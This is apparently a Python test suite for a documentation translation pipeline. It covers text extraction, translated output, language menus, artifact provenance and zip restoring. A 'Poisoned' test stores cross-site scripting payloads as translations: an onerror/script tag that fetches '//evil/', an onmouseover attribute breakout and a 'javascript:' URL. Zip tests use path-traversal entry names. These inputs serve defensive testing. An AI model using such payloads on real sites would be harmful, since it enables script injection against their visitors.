"""Tests for docs_pieces on a small tree. No network."""
import json
from pathlib import Path
from tempfile import TemporaryDirectory
import unittest

import docs_pieces as dp
import docs_translate as tr
import site_locale_import as old

PAGE = """<!doctype html>
<html lang="en"><head><meta charset="utf-8"><meta name="description" content="Learn the language">
<title>Install KScript</title><style>p{color:red}</style></head>
<body><header class="top"><nav><a href="../">Overview</a> <button title="Open the menu">Menu</button></nav></header>
<main><h1 id="a">Install <code>kscript</code></h1><p>Run <code>kscript --version</code> and read the <a href="../x/">guide</a>.</p>
<div class="code-bar"><span class="code-lang">Shell</span></div><pre><code>kscript make app</code></pre>
<ul><li>First item<li>Second item</ul><p>42</p></main><script>var words = "ignore me";</script></body></html>
"""


class Tree(unittest.TestCase):
    def setUp(self):
        folder = TemporaryDirectory()
        self.addCleanup(folder.cleanup)
        self.root = Path(folder.name)
        self.docs = self.root / "docs"
        (self.docs / "guide/errors").mkdir(parents=True)
        (self.docs / "0.4.0").mkdir()
        (self.docs / "assets").mkdir()
        (self.docs / "guide/errors/index.html").write_text(PAGE, encoding="utf-8")
        (self.docs / "index.html").write_text(PAGE.replace("Install KScript", "Welcome"), encoding="utf-8")
        (self.docs / "0.4.0/index.html").write_text(PAGE.replace("Install KScript", "Old"), encoding="utf-8")
        (self.docs / "assets/search.json").write_text(json.dumps([{"heading": "Install", "label": "Guide", "title": "Install KScript", "text": "", "level": "h1", "url": ""}]), encoding="utf-8")

    def locales(self, lang, entries, group="shared"):
        tr.write_locale(self.root / "locales", lang, group, entries)


class Pieces(Tree):
    def test_every_page_round_trips_byte_for_byte(self):
        for page in self.docs.rglob("*.html"):
            text = page.read_text(encoding="utf-8")
            self.assertEqual(dp.serialize(dp.parse(text)), text)

    def test_words_are_pieces_and_code_scripts_and_archives_are_not(self):
        pieces = dp.collect(self.docs)
        sources = {s for _, s in pieces}
        self.assertIn("Install KScript", sources)
        self.assertIn("Open the menu", sources)
        self.assertIn("Learn the language", sources)
        self.assertIn("First item", sources)
        self.assertIn("Second item", sources)
        self.assertNotIn("Old", sources)
        self.assertNotIn("42", sources)
        self.assertFalse([s for s in sources if "ignore me" in s or "kscript make app" in s or "color:red" in s])
        self.assertFalse([s for _, s in pieces if s == "Shell"])
        paragraph = [s for _, s in pieces if s.startswith("Run <code>")]
        self.assertEqual(len(paragraph), 1)
        self.assertIn('<a href="../x/">guide</a>', paragraph[0])

    def test_groups_are_the_first_two_path_parts_and_search_has_none(self):
        pieces = dp.collect(self.docs)
        self.assertEqual(pieces[("html", "First item")], {"guide-errors", "index"})
        self.assertEqual(pieces[("text", "Guide")], set())
        self.assertEqual(dp.group_of(Path("lib/html/x/index.html")), "lib-html")
        self.assertEqual(dp.group_of(Path("index.html")), "index")

    def test_the_pieces_file_feeds_the_translator(self):
        out = self.root / "pieces.json"
        self.assertEqual(dp.main(["pieces", str(self.docs), "--output", str(out)]), 0)
        rows = tr.read_pieces(out)
        self.assertIn(("html", "Install KScript"), rows)
        self.assertTrue(all(tr.has_words(source) for (_, source) in rows if source.isalpha()))


class Apply(Tree):
    def apply(self, *extra, langs="fr"):
        out = self.root / "out"
        report = self.root / "missing.json"
        code = dp.main(["apply", str(self.docs), "--locales", str(self.root / "locales"), "--langs", langs,
                        "--output", str(out), "--report", str(report), "--min-coverage", "0", *extra])
        return code, out, report

    def test_translated_pieces_replace_english_and_the_rest_falls_back_with_a_report(self):
        paragraph = [s for (k, s) in dp.collect(self.docs) if s.startswith("Run <code>")][0]
        translated = paragraph.replace("Run", "Lancez").replace("read the", "lisez le")
        self.locales("fr", {dp.key("fr", "html", "Install KScript"): "Installer KScript",
                            dp.key("fr", "html", paragraph): translated,
                            dp.key("fr", "text", "Open the menu"): "Ouvrir le menu"})
        code, out, report = self.apply()
        self.assertEqual(code, 0)
        page = (out / "fr/guide/errors/index.html").read_text(encoding="utf-8")
        self.assertIn("<title>Installer KScript</title>", page)
        self.assertIn('title="Ouvrir le menu"', page)
        self.assertIn('<a href="../x/">guide</a>', page)
        self.assertIn("<code>kscript --version</code>", page)
        self.assertIn('<html lang="fr">', page)
        self.assertIn("First item", page)  # No translation: English.
        missing = json.loads(report.read_text())["fr"]
        self.assertIn(dp.key("fr", "html", "First item"), missing)
        self.assertNotIn(dp.key("fr", "html", "Install KScript"), missing)
        self.assertFalse((out / "fr/0.4.0").exists())
        # The source tree is untouched.
        self.assertIn("Install KScript", (self.docs / "guide/errors/index.html").read_text(encoding="utf-8"))

    def test_the_search_index_is_translated_and_stays_valid_json(self):
        self.locales("fr", {dp.key("fr", "text", "Guide"): "Guide FR", dp.key("fr", "text", "Install"): "Installer"})
        _, out, _ = self.apply()
        data = json.loads((out / "fr/assets/search.json").read_text(encoding="utf-8"))
        self.assertEqual((data[0]["label"], data[0]["heading"], data[0]["title"]), ("Guide FR", "Installer", "Install KScript"))
        self.assertEqual(data[0]["level"], "h1")

    def test_the_output_may_not_overlap_the_input_and_languages_are_checked(self):
        self.assertEqual(dp.main(["apply", str(self.docs), "--locales", str(self.root), "--langs", "fr", "--output", str(self.docs / "x")]), 2)
        self.assertEqual(dp.main(["apply", str(self.docs), "--locales", str(self.root), "--langs", "../x", "--output", str(self.root / "o")]), 2)

    def test_a_full_pass_with_the_fake_translator_leaves_nothing_missing(self):
        pieces = self.root / "pieces.json"
        dp.main(["pieces", str(self.docs), "--output", str(pieces)])

        class Fake:
            def __init__(self):
                self.batches = {}

            def submit(self, lines):
                self.batches[f"b{len(self.batches)}"] = lines
                return f"b{len(self.batches) - 1}"

            def status(self, batch):
                return "completed", {}

            def results(self, batch):
                out = {}
                for line in self.batches[batch]:
                    user = json.loads(line["body"]["input"][1]["content"])
                    rows = [{"id": i["id"], "text": "".join(p if p.startswith("<") else __import__("re").sub(r"[A-Za-z]{2,}", lambda m: "zz" + m.group(0), p)
                                                            for p in __import__("re").split(r"(<[^>]*>)", i["text"]))} for i in user["items"]]
                    out[line["custom_id"]] = json.dumps({"translations": rows})
                return out

        import io
        code = tr.main(["--pieces", str(pieces), "--locales", str(self.root / "locales"), "--langs", "fr", "--state", str(self.root / "s.json"), "--poll", "0"],
                       environ={"OPENAI_API_KEY": "x"}, provider=Fake(), out=io.StringIO(), err=io.StringIO())
        self.assertEqual(code, 0)
        _, out, report = self.apply()
        self.assertEqual(json.loads(report.read_text())["fr"], [])
        page = (out / "fr/guide/errors/index.html").read_text(encoding="utf-8")
        self.assertIn("zzInstall", page)
        self.assertIn("<code>kscript --version</code>", page)
        self.assertEqual(dp.serialize(dp.parse(page)), page)


class Menu(Tree):
    def tree(self, *extra, langs="fr,de", entries=None):
        out = self.root / "out"
        for lang in langs.split(","):
            self.locales(lang, {dp.key(lang, "html", "Install KScript"): "T " + lang, **(entries or {})})
        report = self.root / "m.json"
        code = dp.main(["apply", str(self.docs), "--locales", str(self.root / "locales"), "--langs", langs, "--output", str(out),
                        "--report", str(report), *extra])
        return code, out

    def test_menu_links_are_relative_to_each_page_in_every_tree_and_list_only_offered_languages(self):
        code, out = self.tree("--min-coverage", "0", "--english")
        self.assertEqual(code, 0)
        deep = (out / "fr/guide/errors/index.html").read_text(encoding="utf-8")
        self.assertEqual(deep.count('class="lang-menu"'), 1)
        for expected in ('href="../../../guide/errors/" hreflang="en"', 'href="../../../de/guide/errors/" hreflang="de"',
                         'href="../../../fr/guide/errors/" hreflang="fr" lang="fr" data-lang="fr" aria-current="true"'):
            self.assertIn(expected, deep)
        top = (out / "index.html").read_text(encoding="utf-8")
        self.assertIn('href="./" hreflang="en" lang="en" data-lang="en" aria-current="true"', top)
        self.assertIn('href="fr/" hreflang="fr"', top)
        self.assertIn('<script src="../../assets/docs-menu.js" defer></script></body>', deep)
        self.assertIn('<script src="assets/docs-menu.js" defer></script></body>', top)
        self.assertEqual(deep.count("docs-menu.js"), 1)
        english_deep = (out / "guide/errors/index.html").read_text(encoding="utf-8")
        self.assertIn('href="../../fr/guide/errors/" hreflang="fr"', english_deep)
        self.assertEqual(dp.serialize(dp.parse(english_deep)), english_deep)
        # The menu is never a piece to translate.
        self.assertFalse([s for _, s in dp.collect(out) if "Español" in s or "Deutsch" in s or "Français" in s])

    def test_a_mostly_untranslated_language_is_not_offered_and_has_no_tree(self):
        _, out = self.tree("--english", "--min-coverage", "0.5", langs="fr,de")
        self.assertFalse((out / "fr").exists())
        self.assertFalse((out / "de").exists())
        self.assertNotIn("hreflang=\"fr\"", (out / "index.html").read_text(encoding="utf-8"))
        # Everything translated: offered.
        paragraph_keys = {}
        for (kind, source) in dp.collect(self.docs):
            for lang in ("fr", "de"):
                paragraph_keys[(lang, kind, source)] = "x"
        for lang in ("fr", "de"):
            self.locales(lang, {dp.key(lang, kind, source): source for (lg, kind, source) in paragraph_keys if lg == lang})
        shutil_out = self.root / "out2"
        rc = dp.main(["apply", str(self.docs), "--locales", str(self.root / "locales"), "--langs", "fr", "--output", str(shutil_out), "--english"])
        self.assertEqual(rc, 0)

    def test_unknown_languages_and_english_are_refused(self):
        for lang in ("xx", "en", "../x"):
            self.assertEqual(dp.main(["apply", str(self.docs), "--locales", str(self.root), "--langs", lang, "--output", str(self.root / "o")]), 2)


SITE_PAGE = """<!doctype html>
<html lang="en"><head><meta charset="utf-8"><title>{title}</title>
<meta name="description" content="Download it"><link rel="canonical" href="https://kscript.orimovo.co.uk{path}">
<meta property="og:url" content="https://kscript.orimovo.co.uk{path}"></head>
<body><header class="site-header"><nav><a href="/docs/">Docs</a> <a href="/download/">Download</a> <a href="https://example.com/">Away</a></nav>
<details class="lang-menu"><summary>EN</summary><ul><li><a href="{path}">English</a></li></ul></details></header>
<main><h1>{title}</h1><p>Install <code>kscript</code> today.</p><a href="/#install">Install</a><a href="/assets/x.css">css</a></main></body></html>
"""


class Site(Tree):
    def setUp(self):
        super().setUp()
        self.site = self.root / "site"
        for relative, title, path in (("index.html", "Home", "/"), ("download/index.html", "Download", "/download/"), ("404.html", "Gone", "/404.html")):
            (self.site / relative).parent.mkdir(parents=True, exist_ok=True)
            (self.site / relative).write_text(SITE_PAGE.format(title=title, path=path), encoding="utf-8")
        (self.site / "docs").mkdir()
        (self.site / "docs/index.html").write_text(PAGE, encoding="utf-8")
        (self.site / "fr").mkdir()
        (self.site / "fr/index.html").write_text("stale", encoding="utf-8")

    def apply(self, *extra, entries=None, langs="fr"):
        for lang in langs.split(","):
            self.locales(lang, {dp.key(lang, "html", "Download"): "Telecharger", dp.key(lang, "html", "Home"): "Accueil",
                                dp.key(lang, "html", "Install <code>kscript</code> today."): "Installez <code>kscript</code>.",
                                **(entries or {})}, group="site-index")
        out = self.root / "out"
        code = dp.main(["apply", str(self.docs), "--locales", str(self.root / "locales"), "--langs", langs, "--output", str(out / "docs"),
                        "--site", str(self.site), "--site-output", str(out / "site"), "--min-coverage", "0", *extra])
        return code, out

    def test_site_pieces_come_from_the_sites_own_pages_only(self):
        sources = {s for _, s in dp.collect(self.site, site=True)}
        self.assertIn("Download", sources)
        self.assertNotIn("Learn the language", sources)
        self.assertNotIn("stale", sources)
        groups = {g for groups in dp.collect(self.site, site=True).values() for g in groups}
        self.assertTrue(all(g.startswith("site-") for g in groups))

    def test_translated_site_pages_stay_in_their_language_and_carry_the_menu(self):
        code, out = self.apply("--english")
        self.assertEqual(code, 0)
        page = (out / "site/fr/download/index.html").read_text(encoding="utf-8")
        self.assertIn('<html lang="fr">', page)
        self.assertIn("Telecharger", page)
        self.assertIn('href="/fr/download/"', page)      # Site links keep the language.
        self.assertIn('href="/fr/#install"', page)
        self.assertIn('href="/assets/x.css"', page)      # Assets do not.
        self.assertIn('href="https://example.com/"', page)
        self.assertIn('href="https://kscript.orimovo.co.uk/fr/download/"', page)  # Canonical and og:url.
        self.assertEqual(page.count('class="lang-menu"'), 1)
        self.assertIn('hreflang="en" lang="en" data-lang="en"', page)
        self.assertIn('href="/download/" hreflang="en"', page)
        english = (out / "site/download/index.html").read_text(encoding="utf-8")
        self.assertIn('href="/fr/download/" hreflang="fr"', english)
        self.assertFalse((out / "site/docs").exists())
        for built in (page, english):
            self.assertIn('hreflang="fr" href="https://kscript.orimovo.co.uk/fr/download/"', built)
            self.assertIn('hreflang="x-default" href="https://kscript.orimovo.co.uk/download/"', built)
        self.assertNotIn('rel="alternate"', (out / "site/404.html").read_text(encoding="utf-8"))

    def test_docs_links_follow_the_language_once_the_docs_are_offered(self):
        self.locales("fr", {dp.key("fr", "html", "Install KScript"): "Installer"})
        code, out = self.apply()
        self.assertEqual(code, 0)
        self.assertIn('href="/docs/fr/"', (out / "site/fr/index.html").read_text(encoding="utf-8"))

    def test_a_site_language_below_the_threshold_is_not_written(self):
        code, out = self.apply("--min-coverage", "0.99")
        self.assertEqual(code, 0)
        self.assertFalse((out / "site/fr").exists())

    def test_the_site_needs_its_own_output(self):
        code = dp.main(["apply", str(self.docs), "--locales", str(self.root / "locales"), "--langs", "fr", "--output", str(self.root / "o"),
                        "--site", str(self.site)])
        self.assertEqual(code, 2)


class Poisoned(Tree):
    """Locale files can come from an earlier run, so apply checks each value again."""

    def test_injected_markup_and_attribute_breakouts_are_ignored_and_counted_missing(self):
        paragraph = [s for (k, s) in dp.collect(self.docs) if s.startswith("Run <code>")][0]
        evil = {
            dp.key("fr", "html", paragraph): '<img src=x onerror=alert(1)><script>fetch("//evil/")</script>',
            dp.key("fr", "html", "Install KScript"): "Installer <b>KScript</b>",
            dp.key("fr", "text", "Open the menu"): 'x" onmouseover="alert(1)" data-x="',
            dp.key("fr", "text", "Learn the language"): "Apprendre <script>x</script>",
            dp.key("fr", "text", "Guide"): "javascript:alert(1)",
            dp.key("fr", "html", "First item"): "Premier élément",
        }
        tr.write_locale(self.root / "locales", "fr", "shared", evil)
        out = self.root / "out"
        report = self.root / "m.json"
        self.assertEqual(dp.main(["apply", str(self.docs), "--locales", str(self.root / "locales"), "--langs", "fr", "--output", str(out), "--report", str(report), "--min-coverage", "0"]), 0)
        page = (out / "fr/guide/errors/index.html").read_text(encoding="utf-8")
        for bad in ("onerror", "<script>fetch", "onmouseover", "<b>KScript</b>", "Apprendre <script>"):
            self.assertNotIn(bad, page)
        self.assertIn("Premier élément", page)
        missing = json.loads(report.read_text())["fr"]
        self.assertIn(dp.key("fr", "html", paragraph), missing)
        self.assertIn(dp.key("fr", "text", "Open the menu"), missing)
        self.assertNotIn(dp.key("fr", "html", "First item"), missing)
        search = json.loads((out / "fr/assets/search.json").read_text(encoding="utf-8"))
        self.assertEqual(search[0]["label"], "Guide")

    def test_an_apostrophe_is_fine_in_a_translated_attribute(self):
        self.assertTrue(dp.safe("text", "Open the menu", "Ouvrir l'menu"))
        self.assertFalse(dp.safe("text", "Open the menu", 'a"b'))


class Release(Tree):
    def test_unzip_restores_only_expected_json_and_refuses_anything_else(self):
        import zipfile
        good = self.root / "good.zip"
        with zipfile.ZipFile(good, "w") as z:
            z.writestr("fr/guide.json", "{}")
            z.writestr("denylist.json", "{}")
        self.assertEqual(dp.main(["unzip", str(good), str(self.root / "L")]), 0)
        self.assertTrue((self.root / "L/fr/guide.json").is_file())
        # Never over an existing file: the reviewed seed wins.
        self.assertEqual(dp.main(["unzip", str(good), str(self.root / "L")]), 2)
        for name in ("../x.json", "/etc/x.json", "fr/../../x.json", "fr/a.txt", "a/b/c.json", "run.sh", "fr/a.json\n", "../../fr/a.json", "fr/guide.json"):
            bad = self.root / "bad.zip"
            with zipfile.ZipFile(bad, "w") as z:
                z.writestr(name, "x")
            rc = dp.main(["unzip", str(bad), str(self.root / "M" if name != "fr/guide.json" else self.root / "L")])
            self.assertEqual(rc, 2, name)
        self.assertFalse((self.root / "M").exists())

    def test_the_summary_lists_missing_counts_and_samples_without_failing(self):
        import contextlib
        import io
        pieces = self.root / "p.json"
        dp.main(["pieces", str(self.docs), "--output", str(pieces)])
        report = self.root / "m.json"
        report.write_text(json.dumps({"fr": [dp.key("fr", "html", "First item")], "de": []}))
        buffer = io.StringIO()
        with contextlib.redirect_stdout(buffer):
            self.assertEqual(dp.main(["summary", str(report), "--pieces", str(pieces)]), 0)
        text = buffer.getvalue()
        self.assertIn("First item", text)
        self.assertIn("::warning::", text)
        self.assertEqual(text.count("::warning::"), 1)

    def test_languages_match_the_translator(self):
        import contextlib
        import io
        buffer = io.StringIO()
        with contextlib.redirect_stdout(buffer):
            dp.main(["languages"])
        self.assertEqual(set(buffer.getvalue().strip().split(",")), set(tr.LANGUAGES))

    def test_the_workflow_runs_translation_only_for_a_tag_on_main_and_holds_the_key_in_one_step(self):
        text = (Path(dp.__file__).resolve().parents[1] / ".github/workflows/docs.yml").read_text(encoding="utf-8")
        job = text[text.index("  released:"):text.index("  # Disabled unless the repository variable DOCS_DEPLOY")]
        self.assertIn("github.ref_type == 'tag'", job)
        self.assertIn("github.repository == 'orimovo/kscript-lang'", job)
        self.assertIn('if bash tools/require_released_commit.sh "$GITHUB_REF_NAME"; then', job)
        guard = (Path(dp.__file__).resolve().parent / "require_released_commit.sh").read_text(encoding="utf-8")
        self.assertIn("needs: [site, released]\n    if: ${{ needs.released.outputs.ok == 'true' && ", job)
        self.assertIn("merge-base --is-ancestor", guard)
        self.assertIn("git write-tree", guard)
        self.assertEqual(job.count("secrets.OPENAI_API_KEY"), 1)
        self.assertNotIn("pull_request", job)
        self.assertIn("contents: read", job)
        self.assertNotIn("write", job.split("steps:")[0])
        self.assertIn("docs_pieces.py restore", job)
        self.assertIn("--site target/site", job)
        self.assertEqual(text.count("secrets.OPENAI_API_KEY"), 1)
        triggers = text[:text.index("jobs:")]
        self.assertNotIn("pull_request_target", triggers)


class Provenance(Tree):
    SHA = "a" * 40
    GOOD = {"event": "push", "head_branch": "v1.2.3", "head_sha": SHA, "path": ".github/workflows/docs.yml",
            "head_repository": {"full_name": "o/r"}}

    def trusted(self, **changes):
        run = {**self.GOOD, **changes}
        return dp.trusted_run(run, "o/r", lambda tag: self.SHA if tag == "v1.2.3" else "b" * 40, lambda sha: sha == self.SHA)

    def test_only_the_docs_workflow_on_a_release_tag_on_main_is_trusted(self):
        self.assertTrue(self.trusted())
        self.assertTrue(self.trusted(path=".github/workflows/docs.yml@refs/tags/v1.2.3"))
        self.assertTrue(self.trusted(event="workflow_dispatch"))
        for change in ({"event": "pull_request"}, {"event": "workflow_dispatch", "head_branch": "main"}, {"path": ".github/workflows/evil.yml"},
                       {"head_branch": "v9.9.9"},  # A branch named like a tag: no such tag at that commit.
                       {"head_branch": "main"}, {"head_branch": "v1.2.3-x"}, {"head_sha": "c" * 40},
                       {"head_sha": "short"}, {"head_repository": {"full_name": "fork/r"}}, {"head_repository": None}):
            self.assertFalse(self.trusted(**change), change)
        self.assertFalse(dp.trusted_run(self.GOOD, "o/r", lambda tag: self.SHA, lambda sha: False))
        self.assertFalse(dp.trusted_run(None, "o/r", lambda tag: self.SHA, lambda sha: True))

    def test_restore_uses_the_first_trusted_artifact_and_skips_poisoned_and_expired_ones(self):
        import io
        import zipfile
        import argparse
        buffer = io.BytesIO()
        with zipfile.ZipFile(buffer, "w") as z:
            z.writestr("fr/guide.json", '{"k":"v"}')
        calls = []

        def api(path):
            calls.append(path)
            if "artifacts?name" in path:
                return json.dumps({"artifacts": [
                    {"id": 1, "expired": True, "workflow_run": {"id": 10}},
                    {"id": 2, "expired": False, "workflow_run": {"id": 20}},
                    {"id": 3, "expired": False, "workflow_run": {"id": 30}}]}).encode()
            if path.endswith("/runs/20"):
                return json.dumps({**self.GOOD, "event": "pull_request"}).encode()
            if path.endswith("/runs/30"):
                return json.dumps(self.GOOD).encode()
            if path.endswith("/artifacts/3/zip"):
                return buffer.getvalue()
            raise AssertionError(path)

        args = argparse.Namespace(repo="o/r", target=str(self.root / "L" / "locales"))
        (self.root / "L").mkdir()
        rc = dp.restore_command(args, api=api, tag_commit=lambda t: self.SHA, on_main=lambda s: True)
        self.assertEqual(rc, 0)
        self.assertTrue((self.root / "L/locales/fr/guide.json").is_file())
        self.assertFalse([c for c in calls if "/runs/10" in c or "/artifacts/2/zip" in c])

    def test_restore_with_nothing_trusted_restores_nothing_and_does_not_fail(self):
        import argparse

        def api(path):
            if "artifacts?name" in path:
                return json.dumps({"artifacts": [{"id": 2, "expired": False, "workflow_run": {"id": 20}}]}).encode()
            return json.dumps({**self.GOOD, "head_repository": {"full_name": "fork/r"}}).encode()

        args = argparse.Namespace(repo="o/r", target=str(self.root / "locales"))
        self.assertEqual(dp.restore_command(args, api=api, tag_commit=lambda t: self.SHA, on_main=lambda s: True), 0)
        self.assertFalse((self.root / "locales").exists())


class StoredValues(unittest.TestCase):
    """A stored translation is checked again when it is applied, so a tampered file adds nothing."""
    SOURCE = 'Run <code>kscript run</code> and <a href="/download/">get it</a> now'

    def test_code_text_must_match_the_source(self):
        self.assertTrue(dp.safe("html", self.SOURCE, 'Lauf <code>kscript run</code> und <a href="/download/">hol</a> jetzt'))
        self.assertFalse(dp.safe("html", self.SOURCE, 'Lauf <code>other command</code> und <a href="/download/">hol</a> jetzt'))

    def test_size_and_control_characters_are_refused_for_every_kind(self):
        for kind in ("html", "text"):
            self.assertFalse(dp.safe(kind, "Short", "x" * 100000))
            self.assertFalse(dp.safe(kind, "Short", "Kurz\x00"))

    def test_tags_must_nest_as_opened(self):
        self.assertFalse(dp.safe("html", self.SOURCE, 'Lauf <code>kscript run</code> und </a>hol<a href="/download/"> jetzt'))

    def test_oversized_locale_files_are_refused(self):
        with TemporaryDirectory() as folder:
            (Path(folder) / "fr").mkdir()
            (Path(folder) / "fr/big.json").write_text('{"k": "' + "x" * (9 * 1024 * 1024) + '"}', encoding="utf-8")
            with self.assertRaises(ValueError):
                dp.load_locales(folder, "fr")


class OldWords(unittest.TestCase):
    WORDS = {"Web pages": "Webseiten", "Getting started": "Erste Schritte"}

    def test_a_link_and_a_tab_get_the_words_of_the_old_site(self):
        link = '<a href="/docs/">{} <span aria-hidden="true">→</span></a>'
        tab = '<span aria-hidden="true"><i></i></span><span>{}</span><span>card.kscript</span><code><b>look</b> ui</code>'
        picture = '<a href="/"><img src="/a.png" alt="">{}</a>'
        for piece in (link, tab, picture):
            with self.subTest(piece=piece):
                self.assertEqual(old.wrapped(piece.format("Web pages"), self.WORDS.get), piece.format("Webseiten"))

    def test_a_piece_with_other_words_is_left_for_the_translator(self):
        self.assertIsNone(old.wrapped("<a>Web pages</a> and more", self.WORDS.get))
        self.assertIsNone(old.wrapped("<span>card.kscript</span>", self.WORDS.get))


if __name__ == "__main__":
    unittest.main()
